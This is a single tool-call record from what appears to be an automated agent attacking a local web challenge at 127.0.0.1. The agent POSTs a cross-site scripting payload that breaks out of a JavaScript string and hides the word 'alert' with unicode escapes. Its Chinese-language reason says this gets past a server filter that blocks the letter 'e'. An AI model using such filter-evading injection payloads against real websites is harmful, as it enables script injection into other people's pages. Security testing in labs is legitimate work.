# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"服务端还拦截字母 e；对 alert 全部字母做 \\\\u 转义规避字面字母","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"form":{"name":"\";\\u0061\\u006c\\u0065\\u0072\\u0074`XSS`;//"},"method":"POST","save-packet":true,"timeout":10,"url":"http://127.0.0.1:32775/page"},"identifier":"post_xss_full_unicode"}
```

